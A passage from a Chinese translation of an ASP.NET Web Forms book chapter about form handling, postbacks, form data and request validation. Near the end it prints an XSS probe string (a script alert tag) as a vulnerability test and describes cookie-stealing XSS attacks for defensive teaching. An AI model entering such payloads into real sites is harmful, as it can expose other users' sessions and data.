此 Web 窗体包含一个服务器端 `form` 元素，这是 Visual Studio 在向项目添加 Web 窗体时自动添加的。我们还添加了一个 `button` 和一个服务器端 `span` 元素。我们的目标是在点击 `button` 时在 `span` 元素中显示一条消息，您可以在清单 30-2 中看到我们如何实现这一点，该清单显示了 `Default.aspx.cs` 代码隐藏文件的内容。

***清单 30-2***. `Default.aspx.cs` 代码隐藏文件的内容

```
using System;

namespace WorkingWithForms {
    public partial class Default : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack) {
                if (Request.Form["action"] == "click") {
                    result.InnerText = "The button was clicked!";
                } else {
                    result.InnerText = "The button was not clicked";
                }
            }
        }
    }
}
```

这是一个简单的示例，但它涉及 ASP.NET Framework 处理表单的方式。您可以通过启动应用程序来测试该示例。`Default.aspx` Web 窗体将被自动请求，当您点击 `button` 元素时，您将看到如图 30-1 所示的结果。

![9781430242543_Fig30-01.jpg](img/9781430242543_Fig30-01.jpg)

图 30-1. 在示例 Web 窗体中点击按钮元素的效果

### 添加 jQuery

我们将在本章中使用 jQuery 来演示富 UI 控件功能的几种替代方法。要将 jQuery 添加到项目中，请从 Visual Studio 的“项目”菜单中选择“管理 NuGet 包”，在“联机”部分找到 jQuery，然后单击“安装”按钮下载并安装该包。（我们在第 4 章中提供了更详细的说明。）该包将在项目中创建一个 `Scripts` 文件夹，其中包含 jQuery 文件。我们目前不需要对 jQuery 做任何操作——我们将在本章后面使用它。

### 理解服务器端 Form 元素

我们将从仔细查看添加到示例项目中的简单 Web 窗体开始本章——起点是 Visual Studio 自动添加到 `Default.aspx` 文件中的 `form` 元素：

```
...
```



### 服务器端表单元素

`<form id="form1" runat="server">` ...

大多数服务器端 HTML 元素都非常简单，并提供编程方式来从代码隐藏类配置元素——我们在第 29 章中演示了这一点，并在第 33 章中详细介绍了这些控件。

然而，服务器端`form`元素有所不同，因为当它为响应生成 HTML 时，它还会负责写出其他 ASP.NET 功能所需的元素，例如视图状态（我们在第 32 章中描述）。如果你不需要依赖这些功能，可以使用常规的`form`元素，但通常更简单的方法是使用服务器端`form`元素，并通过`Page`指令或直接应用于元素的属性来禁用不需要的功能（例如，参见第 18 章了解如何禁用视图状态）。

服务器端`form`元素在代码隐藏类中由`HtmlForm`对象表示，该对象定义在`System.Web.UI.HtmlControls`命名空间中。你可以通过其`id`属性值定位控件（使用我们在第 29 章中展示的技术），或者使用`Page`类定义的`Form`属性。`HtmlControls`类定义了表 30-1 中所示的属性。（这些属性是基类（包括我们在第 29 章中描述的`Control`类）定义的成员之外的附加属性。）

**表 30-1. `HtmlControls`类定义的属性**

| 名称 | 描述 |
| --- | --- |
| `Action` | 获取或设置 HTML 元素上`action`属性的值。 |
| `DefaultButton` | 获取或设置一个`Button`控件的名称，当用户按下 Enter 键时，该控件将提交表单。详见下一节。 |
| `DefaultFocus` | 获取或设置当表单显示时将获得焦点的控件名称。详见下一节。 |
| `Enctype` | 获取或设置 HTML 元素上`enctype`属性的值。默认值为`application/x-www-form-urlencoded`，但也可以使用`multipart/form-data`或`text/plain`值。 |
| `Method` | 获取或设置用于将表单数据提交到服务器的 HTTP 方法。默认值为`POST`。 |
| `SubmitDisabledControls` | 当设置为`true`时，`HtmlForm`控件会在响应中包含被禁用控件的隐藏表单元素。这允许禁用的控件通过视图状态功能实现有状态行为，我们在第 32 章中描述了这一点。 |
| `Target` | 获取或设置 HTML 元素上`target`属性的值。默认为当前 Web 窗体。 |

你通常不需要更改属性值，因为`form`元素使用了合理的默认值。例如，清单 30-1 中的服务器端元素会生成以下 HTML 标签发送到浏览器：

```
<form method="post" action="Default.aspx" id="form1"> ...
```

`method`属性设置为`post`，`action`设置为将表单提交回生成 HTML 文档的 Web 窗体。

### 使用 `DefaultButton` 和 `DefaultFocus` 属性

`DefaultButton`和`DefaultFocus`属性会向发送给客户端的响应中添加 JavaScript 代码，以配置控件生成的元素。为了演示它们的工作原理，我们在示例项目中添加了一个名为`ControlDefaults.aspx`的 Web 窗体，其内容见清单 30-3。

**清单 30-3. `ControlDefaults.aspx`文件的内容**

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="ControlDefaults.aspx.cs" Inherits="WorkingWithForms.ControlDefaults" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
</head>
<body>
    <form id="form1" runat="server" defaultbutton="button" defaultfocus="text">
        <asp:TextBox ID="text" runat="server" />
        <asp:Button ID="button" runat="server" Text="Submit" />
        <asp:Button ID="otherbutton" runat="server" Text="Cancel" />
    </form>
</body>
</html>
```

这个 Web 窗体使用了`Button`和`TextBox`控件。我们之前没有使用过`TextBox`，但它会生成一个文本`input`元素。我们将`defaultbutton`和`defaultfocus`属性应用于服务器端表单元素，而不是使用`HtmlForm`属性，但效果是一样的。

如果你启动应用程序并请求`ControlDefault.aspx`文件，你会看到由`TextBox`控件生成的文本`input`元素获得了焦点，这意味着你可以直接在该输入元素中键入内容，而无需先选中它。这是通过向响应中添加一段 JavaScript 代码实现的，你可以通过在浏览器中请求 Web 窗体然后查看 HTML 源代码来看到这段代码。你还会看到用于在点击`Button`控件生成的输入元素时提交表单的 JavaScript 代码。我们不打算展示这段 JavaScript 代码，因为它冗长且不那么有趣——而且我们推荐一种完全不同的方法，如下一节所述。

![image](img/sq.jpg) **提示** 如果仅使用`defaultbutton`属性，由指定`Button`控件生成的`input`元素将获得焦点。

### 获得更好的结果

我们不在自己的项目中使用`defaultbutton`和`defaultfocus`属性（或其对应的属性）有两个原因。首先，它们只适用于某些控件——`defaultfocus`属性可用于`TextBox`控件或服务器端`input`元素，这限制不算太大，但`defaultbutton`属性仅适用于富 UI 控件，如`Button`（而你已经知道我们并不特别喜欢这类控件）。

我们不喜欢这些属性的第二个原因是，我们希望控制添加到 HTML 响应中的 JavaScript（就像我们希望控制 Web 应用程序的几乎所有方面一样）。`HtmlForm`控件添加的 JavaScript 相当丑陋且冗长，我们可以通过使用 jQuery 做得更好，这就是我们在本章开头将 jQuery 添加到示例项目中的原因。在清单 30-4 中，你可以看到我们对`ControlDefault.aspx` Web 窗体所做的更改，用 jQuery 替换了`defaultbutton`和`defaultfocus`功能。

**清单 30-4. 将 jQuery 应用于 `ControlDefaults.aspx` 文件**

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="ControlDefaults.aspx.cs" Inherits="WorkingWithForms.ControlDefaults" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <script src="Scripts/jquery-1.8.2.js"></script>
    <script>
        var clientIDs = {
            textId: "#<%: text.ClientID %>",
            buttonId: "#<%: button.ClientID %>",
            formId: "#<%: form1.ClientID %>"
        };

        $(document).ready(function () {
            $(clientIDs.textId).focus();
            $(clientIDs.formId).keypress(function () {
                $(clientIDs.buttonId).click();
            });
        });
    </script>
</head>
<body>
    <form id="form1" runat="server">
        <asp:TextBox ID="text" runat="server" />
        <asp:Button ID="button" runat="server" Text="Submit" />
        <asp:Button ID="otherbutton" runat="server" Text="Cancel" />
    </form>
</body>
</html>
```

我们在 Web 窗体中添加了两个`script`元素。



第一个脚本加载了 jQuery 库，第二个脚本包含我们的自定义代码，用于重现 `defaultbutton` 和 `defaultfocus` 属性的功能。这是我们首次向你展示与控件配合使用的 jQuery 代码，你会注意到我们定义了一个对象，其属性通过代码块进行设置。我们这样做是因为 ASP.NET 为控件生成的元素生成 `id` 属性值的方式。我们在第 31 章中解释了其工作原理以及为何必须使用 `ClientID` 属性。目前，只需知道 `clientIDs` 对象中的属性包含了发送到浏览器的 HTML 元素的 `id` 值即可。我们使用 jQuery 的 `focus` 方法将焦点赋予文本 `input` 元素，并使用 `keypress` 方法设置一个 JavaScript 事件处理程序，该处理程序模拟了当用户按下 Enter 键时点击 `submit input` 元素的效果。（我们本可以简化此过程，通过直接提交表单来响应按键，但我们希望精确地重现 `defaultbutton` 的功能。）jQuery 让 Web Form 看起来更冗长，但它生成了更简单的 HTML 文档——当我们检查 `ControlsDefaults.aspx` 文件时，可以清晰地看到我们正在处理的代码。而且我们的 jQuery 方法适用于任何元素，而不仅仅是控件生成的元素。

### 检测表单提交和回发

Web Forms 处理 `form` 元素的方式常常令人困惑——大多数情况下它按预期工作，但偶尔会出现问题，导致无法获得期望的效果。困惑的根源在于 `Page.IsPostBack` 属性，我们用它来检测用户是否已向应用程序提交了数据。在本章开始时设置示例项目时，我们在 `Default.aspx.cs` 代码隐藏类中使用了此属性。以下是所用代码的回顾：

```
using System;
namespace WorkingWithForms {
    public partial class Default : System.Web.UI.Page {
        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack) {
                if (Request.Form["action"] == "click") {
                    result.InnerText = "The button was clicked!";
                } else {
                    result.InnerText = "The button was not clicked";
                }
            }
        }
    }
}
```

这是处理表单的典型方式。我们通过检查 `IsPostBack` 属性来确认正在处理回发，然后通过 `Request.Form` 集合获取表单数据（我们将在本章后面更详细地解释这一点）。

之所以产生困惑，是因为 `IsPostBack` 属性的名称具有误导性——术语 *post* 让人误以为表单已通过 HTTP POST 方法发送到服务器——但事实并非如此。实际上，对于任何包含视图状态数据的请求，无论使用何种 HTTP 方法，`IsPostBack` 属性都会返回 `true`。我们可以通过对 `Default.aspx` 文件中的 `form` 元素进行简单修改来了解其工作原理，如清单 30-5 所示。

**清单 30-5**。更改用于在 Default.aspx 文件中发送表单数据的 HTTP 方法

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="WorkingWithForms.Default" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
</head>
<body>
    <form id="form1" runat="server" method="get">
        <button type="submit" name="action" value="click">Click Me</button>
        <span id="result" runat="server"></span>
    </form>
</body>
</html>
```

![image](img/sq.jpg) **提示** 即使 Web Form 的视图状态功能已被禁用，ASP.NET 也会向表单添加视图状态元素。

这样做的一个原因是为了支持 `IsPostBack` 功能以及依赖它的丰富 UI 控件。另一个原因是为了支持控件状态功能，我们将在第 32 章中描述。

我们为 `method` 属性设置了一个值，指定表单应通过 GET 请求提交——这覆盖了 `HtmlForm` 控件使用的默认值（该默认值指定了 POST 请求）。要查看此更改的效果，请启动应用程序并请求 `Default.aspx` Web Form。当你点击按钮时，你将看到图 30-2 所示的结果——即使你点击了按钮，也会看到一条消息告诉你按钮未被点击。

![9781430242543_Fig30-02.jpg](img/9781430242543_Fig30-02.jpg)

图 30-2。从 HTML 表单获得意外结果

`IsPostBack` 属性返回 `true`，因为请求包含视图状态数据，你可以看到这些数据已添加到请求 URL 的查询字符串中，如下所示：

```
http://localhost:8261/Default.aspx?__VIEWSTATE=%2FwEPDwUKMTc5NTg3NTg3NGRk&action=click
```

你会看到不同的视图状态字符序列，因为默认情况下数据是加密和签名的。结果是，即使我们发出的是 GET 请求，`IsPostBack` 属性也会返回 `true`。（表单数据也编码在 URL 中，你可以在 URL 末尾看到，其中查询字符串参数 `action` 的值为 `click`。）

显示无意义消息的原因是我们通过查看 `HttpRequest.Form` 集合来确定 `button` 元素是否被点击——但只有当表单编码在请求正文中时，该集合才会填充数据，而这仅发生在 `POST` 请求中。我们没有找到期望的 `form` 数据值，因此假设 `button` 元素并未导致表单提交。有两种方法可以解决此问题，我们将在以下部分中解释。

#### 在查询字符串中查找表单数据

避免意外回发行为的第一种方法是在查询字符串中查找数据值——这扩大了代码隐藏类的范围，使其既能处理 GET 请求，也能处理 POST 请求。我们可以通过 `HttpRequest.QueryString` 属性获取查询字符串值，但更简单的方法是使用 `HttpRequest` 类自身实现的数组样式索引器，该索引器映射到 `Params` 集合，我们在第 13 章中描述过。此集合是来自请求的不同数据源的组合，包括查询字符串和表单数据，你可以在清单 30-6 中看到我们如何使用此功能。

**清单 30-6**。在 Default.aspx.cs 文件中使用 HttpRequest.Params 集合从回发中获取数据

```
using System;

namespace WorkingWithForms {
    public partial class Default : System.Web.UI.Page {
        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack) {
                if (Request["action"] == "click") {
                    result.InnerText = "The button was clicked!";
                } else {
                    result.InnerText = "The button was not clicked";
                }
            }
        }
    }
}
```

更改很简单——我们将检查 `Request.Form["action"]` 改为检查 `Request["action"]`，以查看 `button` 元素是否被点击。这个小小的更改修复了我们在上一个示例中看到的问题，使得点击按钮时始终在响应中显示正确的消息。

![image](img/sq.jpg) **警告** 此技术的效果是支持通过 HTTP GET 请求提交的 HTML 表单。正如我们在[第 16 章](#9781430242543_Ch16.



xhtml），GET 请求是*可寻址的*，这意味着它们只能用于不会永久改变应用程序状态的请求。举个更具体的例子，如果你的 Web 表单列出了我们在第 26 章中使用的会员数据库中的用户，那么使用这种技术是可以的，但如果你允许用户删除或编辑用户记录，则*不可以*。对于需要改变应用程序状态的 Web 表单，你必须使用下一节中的技术。

### 检查 POST 请求

前面几节的示例通过将 GET 和 POST 请求视为等效，从而拓宽了 Web 表单可以处理的请求范围。另一种方法是通过确保我们只响应 POST 请求来*缩小*范围。我们可以通过读取 `HttpRequest.HttpMethod` 属性的值来确定 HTTP 方法，如清单 30-7 所示。

**清单 30-7**。在 `Default.aspx.cs` 文件中检查 POST 请求

```
using System;

namespace WorkingWithForms {
    public partial class Default : System.Web.UI.Page {
        protected void Page_Load(object sender, EventArgs e) {
            if (Request.HttpMethod == "POST") {
                if (Request.Form["action"] == "click") {
                    result.InnerText = "按钮被点击了！";
                } else {
                    result.InnerText = "按钮未被点击";
                }
            }
        }
    }
}
```

我们不再使用 `IsPostBack` 属性，而是检查 `HttpMethod` 属性。这将我们的响应限制为仅处理 POST 请求，这意味着我们必须更改或移除 `Default.aspx` 文件中 `form` 元素的 `method` 属性，如清单 30-8 所示。

**清单 30-8**。在 `Default.aspx` 文件中更改 Method 属性值

```
...
<form id="form1" runat="server" method="post">
...
```

这是在处理可能改变应用程序状态的请求时应使用的技术。我们用于处理 `Load` 事件的后台代码处理程序将只响应 `POST` 请求，从而巧妙地避免了因错误使用 GET 请求而产生的问题（我们在第 16 章中描述过）。

### 处理表单数据

在上一节中我们有点超前，现在想回过头来讨论处理表单最基本的一个方面：如何获取和处理表单数据。这可能看起来有点奇怪，但代表服务器端 `form` 元素的 `HtmlForm` 控件并不提供对表单数据的访问。相反，我们必须使用 `Request.Form` 属性，该属性返回一个 `NameValueCollection` 对象（定义在 `System.Collections.Specialized` 命名空间中）。为了演示如何从表单元素获取数据，我们添加了 `FormData.aspx` Web 表单，如清单 30-9 所示。

**清单 30-9**。`FormData.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="FormData.aspx.cs" Inherits="WorkingWithForms.FormData" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        div { margin-top: 10px;}
        div.float { float: left; margin: 10px;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div class="float">
            <div>
                输入元素：<input name="regularInput" value="Green" />
            </div>
            <div>
                选择颜色：
                <select name="color">
                    <option>Red</option>
                    <option>Green</option>
                    <option>Blue</option>
                </select>
            </div>
            <div>
                选择城市：
                <input type="radio" name="city" value="London" checked="checked"/> 伦敦
                <input type="radio" name="city" value="New York" title="New York"/> 纽约
            </div>
            <div>
                您同意条款吗？
                <input type="hidden" name="consent" value="false" />
                <input type="checkbox" name="consent" value="true" />
            </div>
            <div>
                <button type="submit" name="button" value="Button 1">按钮 1</button>
                <input type="submit" name="button" value="Button 2" />
            </div>
        </div>
        <div class="float">
            <div>
            结果：
                <ul>
                    <asp:Repeater ItemType="WorkingWithForms.FormKeyValuePair"
                        SelectMethod="GetFormData" runat="server">
                        <ItemTemplate>
                            <li><%# Item.Key %> = <%# Item.Value %></li>
                        </ItemTemplate>
                    </asp:Repeater>
                </ul>
            </div>
        </div>
    </form>
</body>
</html>
```

这个 Web 表单包含了表单中最常用的元素。请注意，我们没有对 `input` 元素应用 `runat` 属性，这意味着 ASP.NET 会将这些元素视为字面内容。这是创建表单的基本方式——也是我们最常使用的方式（尽管我们也会使用服务器端 HTML 元素）。我们还添加了一个 `Repeater` 控件，用于在表单回发到服务器时显示数据值。数据项通过 `GetFormData` 后台代码方法获取，该方法返回一个 `FormKeyValuePair` 视图模型对象的枚举。你可以在清单 30-10 中看到我们如何实现 `GetFormData` 方法并定义视图模型类，该清单显示了 `FormData.aspx.cs` 后台代码文件的内容。

**清单 30-10**。`FormData.aspx.cs` 文件的内容

```
using System;
using System.Collections.Generic;
using System.Linq;

namespace WorkingWithForms {

    public class FormKeyValuePair {
        public string Key { get; set; }
        public string Value { get; set; }
    }

    public partial class FormData : System.Web.UI.Page {

        protected void Page_Load(object src, EventArgs args) {
            if (Request.HttpMethod == "POST") {
                DataBind();
            }
        }

        public IEnumerable<FormKeyValuePair> GetFormData() {
            var keys = Request.Form.Keys.Cast<string>().Where(k => !k.StartsWith("__"));
            foreach (string key in keys) {
                yield return new FormKeyValuePair { Key = key,
                    Value = Request.Form[key] };
            }
        }
    }
}
```

`FormKeyValuePair` 类定义了 `Key` 和 `Value` 属性，我们使用它们来为 `Repeater` 控件表达表单数据值。我们通过检查 HTTP 方法来处理 `Load` 事件，如果处理的是 POST 请求，则调用 `DataBind` 方法。我们将在第 35 章中解释此方法的工作原理，但简而言之，它会强制数据控件（如 `Repeater`）调用由 `SelectMethod` 属性指定的方法，并重新生成其内容元素。



如果我们没有这样做，视图状态特性将意味着当请求 Web Form 时（此时尚无表单数据可用），`Repeater` 控件会调用 `SelectMethod`，并且之后不会再更新它。（我们在第 32 章中详细解释了视图状态。）

在 `GetFormData` 方法中，我们获取由 `HttpRequest.Form` 属性返回的 `NameValueCollection` 对象，并使用 `Keys` 属性获取一个键值序列，这些键值对应于 Web Form 中表单元素的 `name` 属性。我们使用 LINQ 来过滤掉 `HtmlForm` 控件为视图状态和事件验证而添加到表单中的元素，并使用 `yield` 关键字生成一个 `FormKeyValuePair` 对象序列，以便 `Repeater` 控件能够显示表单数据。

![image](img/sq.jpg) **注意** 在 `System.Collections.Generic` 命名空间中有一个强类型的 `KeyValuePair` 类，我们本可以使用它，而不是创建一个自定义视图模型类。问题在于 C# 强类型要求使用 `<` 和 `>` 字符，而这些字符在元素属性中是不允许的。因此，我们发现使用自定义类（例如 `FormKeyValuePair`）更简单。

你可以通过启动应用程序，请求 `FormData.aspx` Web Form，并点击其中一个按钮来查看效果。你将看到表单数据值，如图 30-3 所示。

![9781430242543_Fig30-03.jpg](img/9781430242543_Fig30-03.jpg)

图 30-3. 显示表单数据值

我们使用了这些元素范围，因为它们是你最常在自己的项目中应用的元素。大多数情况下，从表单元素获取值很简单——你只需使用 `name` 属性作为 `HttpRequest.Form` 属性返回的集合的键，就像我们在示例中所做的那样。这对于 `input`、`select` 和单选按钮元素同样适用。

你也可以使用此技术创建一组按钮，并判断用户点击了哪一个——诀窍在于为所有按钮分配相同的 `name` 值，并改变 `value` 属性。你可以通过使用不同的 `name` 值来支持多组按钮。

有一个元素需要特别注意——复选框。你可以看到我们定义了一个复选框和一个同名的隐藏元素，如下所示：

```
... <input type="hidden" name="consent" value="false" />
<input type="checkbox" name="consent" value="true" /> ...
```

我们这样做是因为未选中的复选框不会向 `HttpRequest.Form` 集合添加值。为了解决这个问题，我们添加了一个具有相同 `name` 且 `value` 属性设置为 `false` 的 `hidden` 元素。如果复选框未选中，那么 `HttpRequest.Form` 中该 `name` 的值将为 `false`。如果复选框被选中，那么 `HttpRequest.Form` 的值将是两个元素的组合——字符串 `false, true`，如图 30-3 所示。当你使用此技术时，需要注意不要假设选中的复选框会产生 `true` 值。

### 使用服务器端 HTML 元素来保持状态

当你测试示例时，你会注意到提交 Web Form 后，表单会恢复为默认值。这是因为我们没有将传入的数据值应用到输出 HTML 响应中的表单元素——实际上，如果不使用服务器端 HTML 控件，就没有办法保持这些值。

只需将 `runat` 属性添加到表单元素并将其值设置为 `server`，即可启用视图状态。数据值仍然可以通过 `HttpRequest.Form` 集合获取，尽管你也可以使用为服务器端 HTML 元素控件自动生成的字段。

请确保为你应用了 `runat` 属性的元素设置 `id` 属性值；否则，ASP.NET 会使用唯一的控件 ID 来写入 `name` 属性（我们在第 31 章中解释了控件 ID 是如何生成的）。

#### 理解单表单限制

正如我们之前所解释的，`HtmlForm` 控件负责将隐藏的视图状态和事件验证元素添加到发送给客户端的响应中。这种方法的结果是，一个 Web Form 只能包含一个服务器端 `form` 元素。这是 ASP.NET 早期遗留的问题，虽然今天看来意义不大，但短期内不会改变，因为 ASP.NET 框架的优势之一就是向后兼容性。

这个限制经常被误解，被认为意味着 Web Form 只能有一个 `form` 元素，但事实并非如此。我们可以根据需要向 Web Form 添加任意数量的 `form` 元素——但其中只能有一个可以拥有 `runat` 属性，并在代码隐藏类中由 `HtmlForm` 控件表示。

![image](img/sq.jpg) **提示** 你可以将所有内容放入一个表单元素中——这也是大多数 Web Form 项目的做法。当你将独立创建且需要特殊表单请求处理的功能整合在一起时，这种模型会变得难以管理。我们最近遇到的一个例子是，一个身份验证平台需要一组特定的表单元素名称，如果提交了任何额外的表单元素，就会拒绝身份验证请求。在这种情况下，多个表单就非常有用。

我们添加到 Web Form 中的其他 `form` 元素仍然可以回发到应用程序，但存在一些限制，我们需要做一些额外的工作才能使它们有用；然而，这真的只是*一点点*额外工作，而且正如我们所解释的，其好处可能非常显著。

Web Form 中的额外 `form` 元素不能包含丰富的 UI 控件。我们可以使用服务器端 HTML 控件，但它们的状态不会被视图状态特性保留，因为这是由 `HtmlForm` 控件处理的。我们还必须在 `form` 元素上指定 HTTP 方法以及数据将发布到的 Web Form 的属性。为了演示额外的 `form` 元素如何工作，我们在示例项目中添加了一个名为 `MultiForm.aspx` 的 Web Form，其内容见代码清单 30-11。

***代码清单 30-11***. MultiForm.aspx 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="MultiForm.aspx.cs" Inherits="WorkingWithForms.MultiForm" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        div { margin-bottom: 10px;}
        label { width: 100px; display:inline-block}
        input[type=submit] {width: 120px;}
    </style>
</head>
<body>
    <div>
        <form id="form1" runat="server">
            <label>输入一种颜色：</label>
            <asp:TextBox ID="color" Text="Green" runat="server"/>
            <asp:Button ID="button1" Text="提交颜色"
                OnClick="ButtonClick" runat="server"/>
        </form>
    </div>
    <div>
        <form method="post" action="MultiForm.aspx">
            <label>输入一个城市：</label>
            <input id="city" value="London" runat="server" />
            <input type="submit" id="button2" value="提交城市" runat="server" />
        </form>
    </div>
    <div id="result" runat="server"></div>
</body>
</html>
```

我们声明了两个 `form` 元素。第一个是服务器端表单，它使用 `TextBox` 和 `Button` 丰富的 UI 控件来提示用户输入一种颜色。`Button` 控件被配置为，当该控件生成的 `input` 元素用于提交表单时，调用代码隐藏类中的 `ButtonClick` 方法。



我们不必使用富 UI 控件，但这是 Web Form 中唯一*可以*使用它们的地方，因为它们依赖于`HtmlForm`控件生成隐藏元素的方式。（如果你尝试将富 UI 控件添加到没有`runat`属性的`form`元素中，将会收到错误。）第二个`form`元素使用服务器端 HTML 元素来实现相同的效果，使用了与另一个表单中的富 UI 控件生成的相同类型的`input`元素。该 Web Form 还包含一个服务器端`div`元素，我们将用它来显示一条消息，指示哪个表单被提交到了服务器。你可以在清单 30-12 中看到代码隐藏类。

***清单 30-12***. `MultiForm.aspx.cs` 代码隐藏类的内容

```
using System;

namespace WorkingWithForms {
    public partial class MultiForm : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (Request.HttpMethod == "POST" && Request.Form["button2"] != null) {
                result.InnerText = string.Format("The city is {0}",
                    Request.Form["city"]);
                city.Value = Request.Form["city"];
            }
        }

        protected void ButtonClick(object sender, EventArgs e) {
            result.InnerText = string.Format("The color is {0}", color.Text);
        }
    }
}
```

我们能够使用本章前面展示的技术，在同一个代码隐藏类中处理两个表单。结果是两个表单都从用户那里收集一个值，该值显示在服务器端`div`元素中。我们对服务器端表单使用了富 UI 事件处理功能，但这严格来说是可选的，我们可以处理`Load`事件以保持一致性来处理两个表单，如清单 30-13 所示。

***清单 30-13***. 在 `MultiForm.aspx.cs` 文件中处理两个表单

```
using System;

namespace WorkingWithForms {
    public partial class MultiForm : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (Request.HttpMethod == "POST" && Request.Form["button2"] != null) {
                result.InnerText = string.Format("The city is {0}",
                    Request.Form["city"]);
                city.Value = Request.Form["city"];
            } else if (Request.Form["button1"] != null) {
                result.InnerText = string.Format("The color is {0}", color.Text);
            }
        }

        protected void ButtonClick(object sender, EventArgs e) {
            // do nothing
        }
    }
}
```

![image](img/sq.jpg) **提示** 我们保留了代码隐藏文件中的`ButtonClick`方法，这样我们就不必编辑 Web Form 并移除`OnClick`属性。

我们提到过，额外的`form`元素不支持视图状态，这就是为什么我们在代码隐藏类的`Load`事件处理程序中添加了这条语句：

```
... city.Value = Request.Form["city"]; ...
```

当提交额外的表单时，我们更新服务器端文本`input`元素的`Value`属性，以反映提交的表单值。这是必需的，因为会创建一个新的服务器端控件实例来生成响应，并且该实例将使用 Web Form 中指定的值进行配置。为了保留用户所做的更改，我们需要用用户输入的值覆盖该值。我们不需要为富 UI 控件执行此操作，因为它们能够使用视图状态，视图状态会自动保留这些更改。

![image](img/sq.jpg) **注意** 更改仅针对被提交的表单保留。当我们提交额外的表单时，隐藏的视图状态元素不会发送到服务器，因此无法用于恢复富 UI 控件的状态。

当我们提交服务器端表单时，请求中不包含另一个表单中元素的值。在这两种情况下，未提交的表单中的文本`input`元素都会恢复为 Web Form 中指定的默认值。

### 理解请求验证

默认情况下，ASP.NET 在表单发布时会对其进行检查，以确保用户没有尝试将危险字符串推送到应用程序中，这个过程称为*请求验证*。我们在第 12 章中展示了如何使用编码代码片段时，简要提到了危险输入的问题，但为了更详细地演示这个问题，我们创建了一个名为`Valid.aspx`的 Web Form，你可以在清单 30-14 中看到其内容。

***清单 30-14***. `Valid.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Valid.aspx.cs" Inherits="WorkingWithForms.Valid" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        div { margin: 10px 0;}
        input { margin: 0 10px;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
    <div>Enter your name:<input name="name" /></div>
    <div>Enter some HTML:<input name="html" /></div>
    <div><button type="submit">Submit</button></div>
    <div>The name value you entered was: <span id="nameResult" runat="server" /></div>
    <div>The HTML you entered was: <span id="htmlResult" runat="server" /></div>
    </form>
</body>
</html>
```

![image](img/sq.jpg) **提示** 请求验证是检查危险输入的过程。同样重要的是*数据验证*，即确保用户输入了合适的值，并在得到无法处理的内容时报告错误。我们将在第 34 章中介绍 ASP.NET 数据验证。

我们定义了两个`input`元素，用于收集用户的姓名和一段 HTML 片段。这是一个简单的 Web Form，但它向我们展示了两个重要的场景——当我们不允许不安全字符时，以及当我们允许它们时（后一种场景不太常见，但在需要允许用户创建格式化文本时会出现，例如在讨论板或协作编辑中）。清单 30-15 展示了`Valid.aspx.cs`代码隐藏文件。

***清单 30-15***. `Valid.aspx.cs` 代码隐藏文件的内容

```
using System;
using System.Web;

namespace WorkingWithForms {
    public partial class Valid : System.Web.UI.Page {
        protected void Page_Load(object sender, EventArgs e) {

        }
    }
}
```

我们向你展示代码隐藏类，即使我们还没有添加任何代码语句，因为我们将演示不同的验证行为，并且我们希望明确其中一些行为是在没有任何代码隐藏类干预的情况下执行的。

#### 什么是危险输入？

危险输入是浏览器会将其解释为有效 HTML 元素（而不是内容）的任何字符串。危险输入可能是意外输入的，但通常是试图以某种方式破坏应用程序。最常见的破坏类型是*跨站脚本攻击*（称为*XSS*），其中`script`元素作为`input`提供给应用程序，希望应用程序会在响应中显示`input`的内容，理想情况下是针对不同用户的响应。Web 浏览器会执行`script`元素中的 JavaScript 代码，认为它是 HTML 文档的合法部分。



### XSS 攻击与请求验证

### XSS 攻击类型

有不同类型的 XSS 攻击，但我们最常见的是请求劫持（request hijacking），即请求被发送到攻击者的服务器，目的是捕获安全凭证或窃取会话 cookie，以便攻击者可以创建看似属于用户当前会话的请求（这通常被称为*会话模拟*）。

### 漏洞快速测试

快速测试漏洞的方法是在表单的`input`字段中输入`<script>alert('XSS')</script>`并提交表单到服务器。如果你在请求显示输入值的 Web Form 时浏览器弹出警告框，那么你就遇到了问题。这不是一个全面的测试，但这是一个很好的起点。我们将在本章后面演示请求劫持。

### 使用急切请求验证

*急切请求验证*是 ASP.NET 4 中的默认行为，它意味着在请求到达时检查所有表单输入中是否包含危险内容。要设置此行为，我们需要在`Web.config`文件中添加一个属性，如清单 30-16 所示。

***清单 30-16***. 在 Web.config 文件中设置请求验证样式

```xml
<?xml version="1.0"?>
<configuration>
    <system.web>
      <compilation debug="true" targetFramework="4.5" />
      <httpRuntime targetFramework="4.5"requestValidationMode="4.0"  />
    </system.web>
</configuration>
```

`httpRuntime`元素上的`requestValidationMode`属性控制 ASP.NET 使用的请求验证样式。该属性的值必须是一个数字，对于急切验证，该值必须为`4.0`。

